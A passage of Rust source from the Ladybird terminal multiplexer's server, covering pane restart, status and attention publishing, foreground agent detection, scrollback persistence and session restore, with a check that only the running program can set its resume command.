            }
            p.exit_code = None;
            p.status = Status {
                state: StatusState::Idle,
                reason: None,
                since: now_s(),
                source: StatusSource::Heuristic,
            };
            p.clone()
        };
        {
            let mut inner = rt.inner.lock();
            inner.tracker.on_restart();
            inner.set_agent(pane.agent);
            inner.attn.on_restart();
            let last = inner.stamp();
            done.status = last;
            done.attention = last;
        }
        rt.wait_tx.send_modify(|w| {
            w.exit_code = None;
            w.state = StatusState::Idle;
            w.need = None;
        });
        drop(done);
        crate::attention::with(self, &rt, |_| {});
        match go {
            Some(go) => self.goes_on(num, go),
            None => drop(self.going_on.lock().remove(&num)),
        }
        let pid = self
            .spawn_into(
                &rt,
                &pane.command,
                &pane.cwd,
                self.fleets.pane_env(&pane),
                pane.cols,
                pane.rows,
            )
            .map_err(|e| ApiErr::internal(crate::limits::explain_spawn(&e)))?;
        let out = {
            let mut m = self.model.lock();
            m.panes.get_mut(&num).map(|p| {
                p.pid = pid;
                p.clone()
            })
        };
        self.changed();
        out.ok_or_else(|| ApiErr::not_found("pane vanished"))
    }

    /// An agent that was to go on with a conversation has ended at once, with an error and before
    /// anybody typed: there is none, or it cannot be opened. A new one starts instead. Once: the
    /// next end is the end.
    fn starts_afresh(self: &Arc<Self>, rt: &Arc<PaneRt>, code: i32) -> bool {
        let Some(Going::Since(at, go)) = self.going_on.lock().remove(&rt.num) else {
            return false;
        };
        let Some(command) = go.fresh else {
            return false;
        };
        // The end of a shell is no answer of the agent that was typed into it (typed.rs).
        let shell = self.model.lock().is_shell(rt.num);
        if !is_error(code) || shell || at.elapsed() > NOTHING_THERE || !self.untouched(rt.num) {
            return false;
        }
        let (srv, rt) = (self.clone(), rt.clone());
        let pass = self.gate.join("a new conversation");
        // Not here: this is the thread that reads from all panes.
        self.rt.spawn_blocking(move || {
            let _pass = pass;
            if srv.shutting.load(Ordering::SeqCst) {
                return;
            }
            let mut text = b"\r\n".to_vec();
            text.extend_from_slice(&dim(&format!(
                "It ended with exit code {code}, so a new conversation starts."
            )));
            let go = Go::on(command);
            if let Err(e) = srv.respawn(rt.num, Some(&go), &text) {
                srv.stays_without(&rt, &go.command, &e.message);
            }
        });
        true
    }

    /// Close a pane: kill its process, remove it from the layout.
    pub fn close_pane(&self, num: u32) -> bool {
        let removed = self.model.lock().remove_pane(num);
        self.closed.forget(num);
        self.going_on.lock().remove(&num);
        if let Some(h) = self.history.get() {
            h.forget_pane(num);
        }
        let rt = self.panes.lock().remove(&num);
        if let Some(rt) = &rt {
            rt.kill();
            let subs: Vec<Arc<ConnQueue>> = rt.close();
            for c in subs {
                c.attached.lock().remove(&num);
                c.drop_pane(num);
            }
            self.freed.store(true, Ordering::Relaxed);
            self.scroll_dirty.notify_one();
        }
        self.forget_text(num);
        if removed.is_some() || rt.is_some() {
            self.changed();
            self.fleets.poke();
            true
        } else {
            false
        }
    }

    /// Delete the saved text of a pane, in the backups too.
    pub fn forget_text(&self, num: u32) {
        let _ = std::fs::remove_file(self.home.join("scrollback").join(format!("p{num}.bin")));
        crate::backup::forget_text(&self.home, num);
    }

    // ---------- status / term events ----------

    /// `status.set`: what a program says about itself.
    pub fn set_status(&self, rt: &PaneRt, state: StatusState, reason: Option<String>) {
        let cfg = self.attn.get();
        let mut done = rt.published.lock();
        let (attention, due) = {
            let mut g = rt.inner.lock();
            let inner = &mut *g;
            inner.tracker.set_manual(state, reason.clone());
            inner.attn.on_status(state);
            let attention = crate::attention::refresh(inner, Instant::now(), &cfg);
            // States found before this one no longer count.
            let last = inner.stamp();
            done.status = last;
            done.attention = last;
            (attention, inner.attn.look_due(&inner.tracker))
        };
        self.store(
            rt,
            Some((state, reason, StatusSource::Protocol)),
            false,
            attention,
        );
        drop(done);
        if due.is_some() {
            self.look_by(due);
        }
    }

    /// Output arrived in a pane whose status is to be looked at by `due` (None: at no known time).
    /// Wakes [`ticker`] if it would sleep longer than that, for another pane's sake or for good.
    pub fn look_by(&self, due: Option<Instant>) {
        let due = due.map_or(NO_END - 1, |d| self.ticker_ms(d));
        if self.ticker_until.fetch_min(due, Ordering::SeqCst) > due {
            self.tick.notify_one();
        }
    }

    fn ticker_ms(&self, t: Instant) -> u64 {
        t.saturating_duration_since(self.epoch).as_millis() as u64
    }

    /// Publish what a parse, a tick or the user changed in a pane.
    ///
    /// It was found under the pane lock and arrives here after that was let go, from several
    /// threads. So something found earlier can come later, after the exit in the worst case,
    /// and would then stay for good: it is dropped instead.
    pub fn publish(
        &self,
        rt: &Arc<PaneRt>,
        status: Option<Tracked>,
        attention: Option<crate::attention::Change>,
    ) {
        self.redate();
        if let Some(t) = &status
            && matches!(
                t.state,
                StatusState::Idle | StatusState::Done | StatusState::Failed
            )
        {
            self.git_refresh(rt.num);
        }
        let mut done = rt.published.lock();
        let status = status
            .filter(|t| pty::newer(&mut done.status, t.stamp))
            // Output says nothing about a program that has ended.
            .filter(|_| {
                let m = self.model.lock();
                m.panes.get(&rt.num).is_some_and(|p| p.exit_code.is_none())
            })
            .map(|t| {
                let next = t.state == StatusState::Waiting && t.questions != done.questions;
                done.questions = t.questions;
                ((t.state, t.reason, t.source), next)
            });
        let (status, next_question) = status.unzip();
        let mut late = false;
        let attention = attention.filter(|a| {
            let newer = pty::newer(&mut done.attention, a.stamp);
            late = !newer && a.tell;
            newer
        });
        self.store(rt, status, next_question.unwrap_or(false), attention);
        if late {
            // The later state is out already, but it did not say that the question has changed.
            let m = self.model.lock();
            let now = m.panes.get(&rt.num).map(|p| p.attention.clone());
            drop(m);
            if let Some(a) = now {
                self.emit("pane.attention", json!({ "pane": rt.id, "attention": a }));
            }
        }
    }

    /// Publish the state a pane has now, whether it changed or not.
    pub fn republish(&self, rt: &Arc<PaneRt>) {
        let (status, attention) = {
            let mut g = rt.inner.lock();
            (tracked(&mut g), crate::attention::current(&mut g))
        };
        self.publish(rt, Some(status), Some(attention));
    }

    /// Put a pane's new state in the model, then wake `wait` once with all of it (it answers
    /// from the model), then send the events. The caller holds `rt.published`, which keeps the
    /// three in order between threads. With `next_question` the state counts from now also when
    /// it is the same: one question followed another.
    fn store(
        &self,
        rt: &PaneRt,
        status: Option<(StatusState, Option<String>, StatusSource)>,
        next_question: bool,
        attention: Option<crate::attention::Change>,
    ) {
        let had_status = status.is_some();
        let (status, news) = {
            let mut m = self.model.lock();
            let mut p = m.panes.get_mut(&rt.num);
            let status = status.and_then(|(state, reason, source)| {
                let p = p.as_mut()?;
                if p.status.state == state && p.status.reason == reason && !next_question {
                    return None;
                }
                let new = Status {
                    state,
                    reason,
                    since: now_s(),
                    source,
                };
                Some((new.clone(), std::mem::replace(&mut p.status, new)))
            });
            let news = match (&attention, p) {
                (Some(a), Some(p)) if p.attention != a.state || a.tell => {
                    p.attention = a.state.clone();
                    true
                }
                _ => false,
            };
            (status, news)
        };
        if status.is_some() || attention.is_some() {
            rt.wait_tx.send_modify(|w| {
                if let Some((s, _)) = &status {
                    w.state = s.state;
                }
                if let Some(a) = &attention {
                    w.need = a.state.need;
                    w.ends = a.ends;
                }
            });
        }
        if let Some((status, previous)) = &status {
            self.emit(
                "pane.status",
                json!({ "pane": rt.id, "status": status, "previous": previous }),
            );
        }
        if news && let Some(a) = &attention {
            self.emit(
                "pane.attention",
                json!({ "pane": rt.id, "attention": a.state }),
            );
            self.push.poke();
        }
        if status.is_some() || news {
            self.changed();
        }
        if had_status {
            // Also without a change: it may have worked in between, too fast to be published.
            self.fleets.poke();
        }
    }

    /// Run `f` on the pane state; when it reports a tracker change, publish it.
    pub fn track(&self, rt: &Arc<PaneRt>, f: impl FnOnce(&mut PaneInner) -> bool) {
        let t = {
            let mut g = rt.inner.lock();
            let inner = &mut *g;
            f(inner).then(|| tracked(inner))
        };
        if t.is_some() {
            self.publish(rt, t, None);
        }
    }

    pub(crate) fn git_refresh(&self, num: u32) {
        if let Some(g) = self.git.get() {
            let cwd = self
                .model
                .lock()
                .panes
                .get(&num)
                .map(|p| (p.id.clone(), p.cwd.clone()));
            if let Some((id, cwd)) = cwd {
                g.request(&id, &cwd);
            }
        }
    }

    /// See which agent runs in the foreground of a pane (`claude` that was typed into a shell, say).
    /// Returns whether that is another one than before, or none any more.
    pub fn check_foreground(&self, rt: &Arc<PaneRt>, now: Instant) -> bool {
        // What ends because the server does comes back with it.
        if self.shutting.load(Ordering::SeqCst) {
            return false;
        }
        let Some(leader) = rt.foreground_pid() else {
            return false;
        };
        let before = {
            let inner = &mut *rt.inner.lock();
            let search = match inner.agent_pid {
                Some(pid) => !procinfo::is_in_group(pid, leader),
                None => inner.tracker.is_worth_a_search(now, leader),
            };
            if !search {
                return false;
            }
            inner.agent_pid
        };
        let (shell, known) = {
            let m = self.model.lock();
            let p = m.panes.get(&rt.num);
            (m.is_shell(rt.num), p.is_some_and(|p| p.agent.is_some()))
        };
        let found = procinfo::agent_in(leader, shell || !known);
        let pid = found.as_ref().map(|(pid, _)| *pid);
        let seen = found.and_then(|(_, argv)| Seen::of(&argv, typed_line(rt).as_deref()));
        // One that a script asks something does not make the script an agent.
        let seen = seen.filter(|s| shell || !s.once);
        if seen.is_none() && !shell {
            // A pane started as an agent keeps its agent even if detection misses it.
            return false;
        }
        let agent = seen.as_ref().map(|s| s.agent);
        let typed = seen.as_ref().zip(pid).filter(|_| shell);
        let typed = typed.and_then(|(s, pid)| self.typed_again(s, pid));
        let (other, kept) = {
            let mut m = self.model.lock();
            let m = &mut *m;
            let Some(p) = m.panes.get_mut(&rt.num) else {
                return false;
            };
            let old = std::mem::replace(&mut p.agent, agent);
            let was = match typed.clone() {
                Some(t) => m.typed.insert(rt.num, t),
                None => m.typed.remove(&rt.num),
            };
            // The conversation that it named was that of the agent that is gone.
            let gone = shell && old.is_some() && (before.is_some() || agent.is_none());
            let resume = gone.then(|| p.resume.take()).flatten();
            if agent.is_none()
                && let Some(t) = &was
            {
                self.remember_ended(rt.num, t.clone(), resume);
            }
            (old != agent, gone || was != typed)
        };
        // One that only gives an answer works until its command ends, however quiet it is.
        let talks = agent.filter(|_| seen.as_ref().is_some_and(|s| !s.once));
        let (turned, status, attention) = {
            let inner = &mut *rt.inner.lock();
            let next = inner.agent_pid.is_some() && pid.is_some();
            inner.agent_pid = pid;
            let turned = next || inner.agent != talks;
            // The next one in the same line (`claude; codex`) starts from the beginning.
            let ended = turned && inner.set_agent(None);
            let status = inner.set_agent(talks) || ended;
            if seen.as_ref().is_some_and(|s| !s.task) {
                inner.attn.on_idle_agent();
            }
            let attention = crate::attention::refresh(inner, now, &self.attn.get());
            // Both at once: the output that made somebody look here is published after this look, and until
            // then the pane would be at the prompt with the state of the agent.
            let status = status || attention.is_some();
            (turned, status.then(|| tracked(inner)), attention)
        };
        if status.is_some() || attention.is_some() {
            self.publish(rt, status, attention);
        }
        if other || kept {
            self.changed();
        }
        if turned && agent.is_some() {
            // It was typed to go on with a conversation, and shows its list first.
            let asks = match self.going_on.lock().get_mut(&rt.num) {
                Some(Going::Since(_, go)) => shell && std::mem::take(&mut go.asks),
                _ => false,
            };
            if asks {
                self.asks_which(rt);
            }
        }
        if pid.is_some() {
            // It may have ended meanwhile, and the shell has said so before there was an agent to forget.
            self.check_foreground(rt, now);
        }
        other || turned
    }

    pub fn on_term_event(self: &Arc<Self>, rt: &Arc<PaneRt>, ev: TermEvent) {
        let num = rt.num;
        let id = rt.id.as_str();
        match ev {
            // A closed pane that can still be brought back stays silent.
            TermEvent::Bell | TermEvent::Notify { .. } | TermEvent::ClipboardSet(_)
                if !self.model.lock().panes.contains_key(&num) => {}
            TermEvent::Title(_) | TermEvent::ResetTitle if self.title_pinned(num) => {}
            TermEvent::Title(t) => {
                if self.update(num, |p| std::mem::replace(&mut p.title, t.clone()) != t) {
                    self.emit("pane.title", json!({ "pane": id, "title": t }));
                }
            }
            TermEvent::ResetTitle => {
                let mut t = String::new();
                if self.update(num, |p| {
                    t = default_title(&p.command);
                    std::mem::replace(&mut p.title, t.clone()) != t
                }) {
                    self.emit("pane.title", json!({ "pane": id, "title": t }));
                }
            }
            TermEvent::Cwd(c) => {
                if self.update(num, |p| std::mem::replace(&mut p.cwd, c.clone()) != c) {
                    self.emit("pane.cwd", json!({ "pane": id, "cwd": c }));
                    if let Some(g) = self.git.get() {
                        g.request(id, &c);
                    }
                }
            }
            TermEvent::Bell => {
                self.emit("pane.bell", json!({ "pane": id }));
            }
            TermEvent::Notify { title, body } => {
                self.notify(Some(id), &title, &body);
            }
            TermEvent::ClipboardSet(text) => {
                self.emit(
                    "clipboard",
                    json!({ "text": text, "origin_host": self.hostname }),
                );
            }
            // Tracker effects were applied by the parser; the status is published from there.
            TermEvent::Status { .. } | TermEvent::Report(_) | TermEvent::ReportCleared(_) => {}
            TermEvent::CommandStart { .. } => {
                self.command_starts(rt);
                if let Some(h) = self.history.get() {
                    h.on_command_start(self, rt);
                }
            }
            TermEvent::Resume(cmd) => {
                // OSC 7711 resume= is program output, so anything `cat`ed could set it; only the
                // program actually running may name itself (docs/SECURITY.md, "Resume").
                let fg = rt
                    .foreground_pid()
                    .and_then(crate::procinfo::cmdline_of)
                    .unwrap_or_default();
                let pane_cmd = self
                    .model
                    .lock()
                    .panes
                    .get(&num)
                    .map(|p| p.command.clone())
                    .unwrap_or_default();
                if !cmd.is_empty() && !resume_allowed(&cmd, &pane_cmd, &fg) {
                    crate::log(&format!(
                        "p{num}: ignored OSC 7711 resume for another program"
                    ));
                    return;
                }
                let v = if cmd.is_empty() { None } else { Some(cmd) };
                self.update(num, |p| std::mem::replace(&mut p.resume, v.clone()) != v);
            }
            // Program output: never a name that reads as another pane's id.
            TermEvent::Label(l) if lb_proto::model::pane_number(&l).is_some() => {}
            TermEvent::Label(l) => {
                let v = if l.is_empty() { None } else { Some(l) };
                let mut m = self.model.lock();
                let taken = v.as_ref().is_some_and(|l| {
                    m.panes
                        .iter()
                        .any(|(n, p)| *n != num && p.label.as_deref() == Some(l.as_str()))
                });
                if !taken
                    && let Some(p) = m.panes.get_mut(&num)
                    && p.label != v
                {
                    p.label = v;
                    drop(m);
                    self.changed();
                }
            }
            TermEvent::CommandEnd { block, exit_code } => {
                if let Some(h) = self.history.get() {
                    h.on_command_end(self, rt, block, exit_code);
                }
                self.agent_ended(rt, exit_code);
                self.git_refresh(num);
            }
            TermEvent::Prompt => self.types_agent(rt),
            TermEvent::Progress { .. } | TermEvent::Reply(_) => {}
        }
    }

    /// Mutate a pane; `f` returns whether something changed.
    /// A layout pinned this pane's title (OSC titles are ignored).
    fn title_pinned(&self, num: u32) -> bool {
        self.model
            .lock()
            .restore
            .get(&num)
            .is_some_and(|r| r.title.is_some())
    }

    fn update(&self, num: u32, f: impl FnOnce(&mut Pane) -> bool) -> bool {
        let changed = self
            .model
            .lock()
            .panes
            .get_mut(&num)
            .map(f)
            .unwrap_or(false);
        if changed {
            self.changed();
        }
        changed
    }

    pub fn on_git(&self, pane: &str, info: Option<lb_proto::model::GitInfo>) {
        let Some(num) = lb_proto::model::pane_number(pane) else {
            return;
        };
        self.update(num, |p| std::mem::replace(&mut p.git, info.clone()) != info);
    }

    pub fn on_exit(self: &Arc<Self>, rt: &Arc<PaneRt>, epoch: u64, code: i32) {
        if self.shutting.load(Ordering::SeqCst) || !rt.finish(epoch) || self.starts_afresh(rt, code)
        {
            return;
        }
        let cfg = self.attn.get();
        let mut done = rt.published.lock();
        let (state, attention) = {
            let mut g = rt.inner.lock();
            g.attn.on_exit(code);
            let state = g.tracker.on_exit(code);
            let attention = crate::attention::refresh(&mut g, Instant::now(), &cfg);
            // Whatever was found before the exit and is still on its way is out of date now.
            let last = g.stamp();
            done.status = last;
            done.attention = last;
            (state, attention)
        };
        let status = crate::closed::exit_status(state, code);
        let found = {
            let mut m = self.model.lock();
            let auto = m.shells.contains(&rt.num);
            m.panes.get_mut(&rt.num).map(|p| {
                p.exit_code = Some(code);
                p.pid = None;
                let same = p.status.state == status.state && p.status.reason == status.reason;
                let previous = (!same).then(|| std::mem::replace(&mut p.status, status.clone()));
                let news = attention.as_ref().is_some_and(|a| {
                    let news = p.attention != a.state;
                    p.attention = a.state.clone();
                    news
                });
                (auto, previous, news)
            })
        };
        if found.is_none() {
            // Closed but not for good yet: remember how it ended for the undo.
            self.closed.on_exit(rt.num, code, status.clone());
        }
        // `wait` answers from the model: everything about the exit is there before it is woken,
        // once, with all of it.
        rt.wait_tx.send_modify(|w| {
            w.exit_code = Some(code);
            w.state = state;
            if let Some(a) = &attention {
                w.need = a.state.need;
                w.ends = a.ends;
            }
        });
        let Some((auto_close, previous, attention_changed)) = found else {
            return;
        };
        let id = &rt.id;
        if let Some(previous) = previous {
            self.emit(
                "pane.status",
                json!({ "pane": id, "status": status, "previous": previous }),
            );
        }
        self.emit("pane.exited", json!({ "pane": id, "exit_code": code }));
        if attention_changed && let Some(a) = &attention {
            self.emit(
                "pane.attention",
                json!({ "pane": id, "attention": a.state }),
            );
        }
        drop(done);
        self.changed();
        self.fleets.poke();
        if auto_close {
            self.close_pane(rt.num);
        }
    }

    // ---------- Lua UI prompts ----------

    /// Ask the client on `conn` to pick / input something. Blocks the calling (Lua) thread.
    pub fn ui_request_blocking(&self, conn: Option<u64>, kind: &str, params: &Value) -> Value {
        let Some(c) = conn.and_then(|id| self.conn_by_id(id)) else {
            return Value::Null;
        };
        // Only an event-subscribed client (the GUI) can answer; `ui.request` is a direct reply
        // and ignores the kinds filter. A plain `lb do` connection never subscribes, so asking it
        // would only block the Lua thread until the timeout.
        if c.filter.lock().is_none() {
            return Value::Null;
        }
        let timeout = ui_timeout(params);
        let rid = format!("u{}", self.next_ui.fetch_add(1, Ordering::Relaxed) + 1);
        let (tx, rx) = oneshot::channel();
        self.ui_pending.lock().insert(rid.clone(), (c.id, tx));
        let mut data = json!({ "request_id": rid, "kind": kind, "title": params.get("title").cloned().unwrap_or(Value::Null) });
        if let Some(items) = params.get("items") {
            data["items"] = items.clone();
        }
        if let Some(ph) = params.get("placeholder") {
            data["placeholder"] = ph.clone();
        }
        c.push_json(
            json!({ "event": "ui.request", "data": data })
                .to_string()
                .into(),
        );
        let out = self.rt.block_on(async {
            tokio::select! {
                v = rx => v.unwrap_or(Value::Null),
                _ = tokio::time::sleep(timeout) => Value::Null,
            }
        });
        self.ui_pending.lock().remove(&rid);
        out
    }

    // ---------- persistence ----------

    /// Snapshot the model and start a fresh journal (shutdown).
    pub fn save_state(&self) -> std::io::Result<()> {
        self.journal.compact(&self.model)
    }

    /// Record a save's result; tells the user when saving starts to fail and when it works again.
    pub fn note_save(&self, what: crate::journal::Saved, r: std::io::Result<()>) {
        use crate::journal::SaveChange;
        match self.save.note(what, &r) {
            Some(SaveChange::Broke) => {
                let e = self.save.error().unwrap_or_default();
                crate::log(&format!("cannot save: {e}"));
                self.tell(
                    "Ladybird cannot save",
                    &format!(
                        "{}: {e}. Everything keeps running, but new tabs, splits and output would \
                         be lost if the server stopped now. Saving is retried every few seconds.",
                        self.home.display()
                    ),
                );
            }
            Some(SaveChange::Fixed) => {
                crate::log("saving works again");
                // A client that never heard about the problem need not hear about the end of it.
                let mut n = self.notices.lock();
                let before = n.len();
                n.retain(|(t, _)| t != "Ladybird cannot save");
                let unheard = n.len() < before;
                drop(n);
                if !unheard {
                    self.tell("Ladybird is saving again", "Nothing was lost.");
                }
            }
            None => {}
        }
    }

    /// Write scrollback snapshots of panes that changed (all panes when `all`). True when some
    /// panes still need a flush: too soon for them, the write failed, or another server is about to go on
    /// from here and must not wait for all of them.
    pub fn flush_scrollback(&self, all: bool) -> bool {
        let dir = self.home.join("scrollback");
        let rts: Vec<Arc<PaneRt>> = self.panes.lock().values().cloned().collect();
        let mut deferred = false;
        let mut result: Option<std::io::Result<()>> = None;
        for rt in rts {
            if !all && self.gate.is_wanted() {
                deferred = true;
                break;
            }
            if !all && !rt.flush_due() {
                deferred |= rt.dirty.load(Ordering::Relaxed);
                continue;
            }
            if !rt.dirty.swap(false, Ordering::Relaxed) && !all {
                continue;
            }
            let t = Instant::now();
            let r = self.save_scrollback(&dir, &rt);
            rt.flushed(t.elapsed());
            if r.is_err() {
                rt.dirty.store(true, Ordering::Relaxed);
                deferred = true;
                result = Some(r);
            } else if result.is_none() {
                result = Some(r);
            }
        }
        if let Some(r) = result {
            self.note_save(crate::journal::Saved::Scrollback, r);
        }
        deferred
    }

    fn save_scrollback(&self, dir: &Path, rt: &PaneRt) -> std::io::Result<()> {
        let file = dir.join(format!("{}.bin", rt.id));
        if rt.take_cleared() {
            crate::backup::forget_text(&self.home, rt.num);
        }
        let snap = rt.snapshot_all();
        crate::make_private_dir(dir)?;
        write_atomic(&file, trim_snapshot(&snap), 0o600)?;
        // Closed in the meantime: `close_pane` takes it off the list first and deletes the file
        // then, which may have been before this one was written.
        if !self.panes.lock().contains_key(&rt.num) {
            let _ = std::fs::remove_file(&file);
        }
        Ok(())
    }

    /// Compress the old scrollback of quiet panes, and give free memory back to the system
    /// when that or a closed pane left some. Returns true when a busy pane is left for later.
    fn save_memory(&self) -> bool {
        let rts: Vec<Arc<PaneRt>> = self.panes.lock().values().cloned().collect();
        let mut freed = self.freed.swap(false, Ordering::Relaxed);
        let mut later = false;
        let compress = self.setting_bool("scrollback_compress", true);
        for rt in rts {
            match rt.compact(compress) {
                Some(did) => freed |= did,
                None => later = true,
            }
        }
        if freed {
            crate::limits::release_free_memory();
        }
        later
    }

    /// Bytes of scrollback that is not compressed, in all panes.
    fn hot_memory(&self) -> u64 {
        let panes = self.panes.lock();
        panes.values().map(|p| p.hot.load(Ordering::Relaxed)).sum()
    }

    /// Compress the old scrollback of panes that are quiet just now, the largest first, until all together
    /// hold no more than `limit` that is not compressed, or `time` is over. Returns whether it did anything, and whether
    /// a busy pane may be quiet at the next look.
    fn save_hot_memory(&self, limit: u64, time: Duration) -> (bool, bool) {
        let until = Instant::now() + time;
        let mut rts: Vec<(u64, Arc<PaneRt>)> = {
            let panes = self.panes.lock();
            let all = panes
                .values()
                .map(|p| (p.hot.load(Ordering::Relaxed), p.clone()));
            all.filter(|p| p.0 > HOT_PANE).collect()
        };
        rts.sort_by_key(|p| std::cmp::Reverse(p.0));
        let mut sum = self.hot_memory();
        let (mut did, mut busy) = (false, false);
        for (had, rt) in rts {
            if sum <= limit || Instant::now() >= until {
                // Not a busy one, but not done either.
                busy |= sum > limit;
                break;
            }
            match rt.compact_hot() {
                Some(d) => did |= d,
                None => busy = true,
            }
            sum = sum.saturating_sub(had.saturating_sub(rt.hot.load(Ordering::Relaxed)));
        }
        if did {
            crate::limits::release_free_memory();
        }
        (did, busy)
    }

    /// Rebuild sessions from the last snapshot plus the journal, and respawn panes. `made`: the
    /// backup of what is restored here, if there is a new one.
    pub fn restore(self: &Arc<Self>, made: Option<&Path>) {
        let Some(loaded) = crate::journal::load(&self.home) else {
            return;
        };
        self.journal.set_loaded_gen(loaded.generation);
        if let Some(text) = &loaded.recovered {
            self.tell("Ladybird recovered your sessions", text);
        }
        let mut model = loaded.model;
        if model.schema > crate::workspace::STATE_SCHEMA {
            self.keep_newer_state(model.schema);
        } else if loaded.recovered.is_none() {
            // Panes that were closed, but the server died before their text was deleted there.
            // Not when the state was damaged or is only half understood, and before the repair:
            // then more than what was closed may be missing.
            let own = crate::backup::own(&self.home);
            for b in own.iter().map(PathBuf::as_path).chain(made) {
                drop_orphans(&b.join("scrollback"), &model);
            }
        }
        model.schema = crate::workspace::STATE_SCHEMA;
        model.version = model.version.max(1);
        model.repair();
        let rules = self.config.read().resume_rules.clone();
        let mut goes = crate::resume::all_again(&model, &rules);
        // (pane, prelude hint, env)
        type Plan = (u32, Vec<u8>, Vec<(String, String)>);
        let mut plans: Vec<Plan> = Vec::new();
        let mut soon = BTreeMap::new();
        for (&num, p) in model.panes.iter_mut() {
            let shell = model.shells.contains(&num) || pty::is_interactive_shell(&p.command);
            let hint;
            let mut env = Vec::new();
            if !shell {
                // A layout's `restore = "rerun"` (workspace.rs) is the only way a plain
                // command runs again; resume commands still win for agents.
                let rerun = model
                    .restore
                    .get(&num)
                    .and_then(|r| crate::workspace::rerun_plan(self, r));
                let shell;
                (hint, env, shell) = self.next_program(p, goes.get(&num), rerun);
                if shell {
                    model.shells.insert(num);
                    goes.remove(&num);
                }
            } else {
                // An agent that was typed into it has ended with it, and is typed again.
                p.agent = None;
                let had = model.typed.remove(&num);
                let had = had.map(|t| self.types_again(p, t, goes.remove(&num)));
                let typed;
                (typed, hint) = had.unwrap_or_default();
                if let Some((go, typed)) = typed {
                    // Should the server end before it is there, the next one knows the same.
                    model.typed.insert(num, typed.clone());
                    soon.insert(num, Going::Soon(go, typed));
                } else {
                    p.resume = None;
                }
            }
            // Bounded like `pane.resize`, whatever state.json or the journal says.
            p.cols = p.cols.clamp(2, 1000);
            p.rows = p.rows.clamp(1, 500);
            p.pid = None;
            p.exit_code = None;
            p.status = Status {
                state: StatusState::Idle,
                reason: None,
                since: now_s(),
                source: StatusSource::Heuristic,
            };
            plans.push((num, hint, env));
        }
        let dir = self.home.join("scrollback");
        drop_orphans(&dir, &model);
        *self.model.lock() = model;
        // First all the old text, which the parse pool reads side by side, then the programs.
        let mut ready = Vec::new();
        for (num, hint, env) in plans {
            let snapshot = std::fs::read(dir.join(format!("p{num}.bin"))).unwrap_or_default();
            let old = !snapshot.is_empty();
            if let Some(rt) = self.old_text(num, snapshot, &hint) {
                ready.push((rt, old, hint, env));
            }
        }
        let mut typing = Vec::new();
        for (rt, old, hint, env) in ready {
            if old {
                rt.renew(RESTORED);
            }
            rt.inject(&hint);
            let go = goes.remove(&rt.num);
            if let Some(go) = &go {
                self.goes_on(rt.num, go);
            } else if let Some(going) = soon.remove(&rt.num) {
                self.going_on.lock().insert(rt.num, going);
                typing.push(rt.clone());
            }
            if self.start_restored(&rt, env) && go.is_some_and(|g| g.asks) {
                self.asks_which(&rt);
            }
        }
        self.types_in_time(typing);
        self.changed();
    }

    /// A downgrade. What this version does not know is dropped at the next save, so the newer file
    /// is kept for the way back.
    fn keep_newer_state(&self, schema: u32) {
        let keep = format!("{}.v{}", crate::journal::SNAPSHOT, schema);
        let copied = std::fs::copy(
            self.home.join(crate::journal::SNAPSHOT),
            self.home.join(&keep),
        );
        let text = format!(
            "state.json was written by a newer Ladybird (schema {}, this server reads {}). \
                 Settings only the newer version knows are ignored; {}.",
            schema,
            crate::workspace::STATE_SCHEMA,
            match copied {
                Ok(_) => format!("the newer file is kept as {keep}"),
                Err(e) => format!("keeping a copy failed: {e}"),
            }
        );
        crate::log(&text);
        self.tell("Older Ladybird server", &text);
    }

    /// Set what a restored pane that was no shell runs now: what it goes on with, the same command
    /// again (`rerun`, with its env), or a shell. Returns what to tell in the pane, the env, and
    /// whether it is a shell.
    fn next_program(
        &self,
        p: &mut Pane,
        go: Option<&Go>,
        rerun: Option<Vec<(String, String)>>,
    ) -> (Vec<u8>, Vec<(String, String)>, bool) {
        let (mut hint, mut env, mut shell) = (Vec::new(), Vec::new(), false);
        let resume = match (go.map(|g| g.command.clone()), rerun) {
            (Some(r), Some(e)) => {
                env = e;
                Some(r)
            }
            (None, Some(e)) => {
                env = e;
                Some(p.command.clone())
            }
            (r, None) => r,
        };
        // An agent whose worktree was deleted must not go on somewhere else.
        let lost = p
            .lineage
            .as_ref()
            .and_then(|l| l.worktree.as_ref())
            .filter(|w| !Path::new(&w.path).is_dir() && Path::new(&p.cwd).starts_with(&w.path));
        if let Some(w) = lost {
            hint.extend_from_slice(
                format!(
                    "\x1b[31m(its worktree {} is gone)\x1b[0m\r\n",
                    lb_term::clean_text(&w.path)
                )
                .as_bytes(),
            );
        }
        match resume.filter(|_| lost.is_none()) {
            Some(cmd) => {
                p.command = cmd;
                hint.extend_from_slice(&go.map(|g| dim(&g.note)).unwrap_or_default());
            }
            None => {
                hint.extend_from_slice(
                    format!(
                        "\x1b[2m(was running: {})\x1b[0m\r\n",
                        lb_shell_join(&p.command)
                    )
                    .as_bytes(),
                );
                p.command = self.default_command();
                p.agent = None;
                shell = true;
            }
        }
        (hint, env, shell)
    }

    /// The runtime of a restored pane, with what it showed (`snapshot`) but no program yet.
    fn old_text(self: &Arc<Self>, num: u32, snapshot: Vec<u8>, hint: &[u8]) -> Option<Arc<PaneRt>> {
        let pane = self.model.lock().panes.get(&num).cloned()?;
        let rt = PaneRt::with_scrollback(
            num,
            pane.cols,
            pane.rows,
            pane.agent,
            self.scrollback_lines(),
        );
        rt.set_shell(&pane.command);
        if let Err(e) = pty::spawn_parser(self, &rt) {
            // No parse pool: no pane can work, but the model stays as saved.
            crate::log(&format!("restore p{num}: thread: {e}"));
            return None;
        }
        {
            let mut inner = rt.inner.lock();
            if !snapshot.is_empty() || !hint.is_empty() {
                inner.attn.on_replay();
            }
            if pane.agent.is_some() {
                inner.tracker.set_restored();
            }
        }
        rt.restore(snapshot);
        self.panes.lock().insert(num, rt.clone());
        Some(rt)
    }

    /// Start the program of a restored pane. Unlike [`Server::start_pane`], a failure never
    /// removes the pane: its place in the layout, its scrollback and its command are the user's.
    /// A program that is gone (a shell uninstalled or moved by an upgrade) falls back to the
    /// default shell; when even that fails (no file descriptors, no processes) the pane stays,
    /// says why, and can be restarted. Returns whether it is its own program that runs.
    fn start_restored(self: &Arc<Self>, rt: &Arc<PaneRt>, mut env: Vec<(String, String)>) -> bool {
        let num = rt.num;
        let Some(pane) = self.model.lock().panes.get(&num).cloned() else {
            return false;
        };
        env.extend(self.fleets.pane_env(&pane));
        let started = match self.spawn_into(rt, &pane.command, &pane.cwd, env, pane.cols, pane.rows)
        {
            Ok(pid) => Ok((pid, None)),
            Err(e) => {
                let shell = self.default_command();
                if shell == pane.command {
                    Err(e)
                } else {
                    self.says_no(rt, &pane.command, &format!("{e:#}"));
                    // No agent, and what it prints first is a greeting.
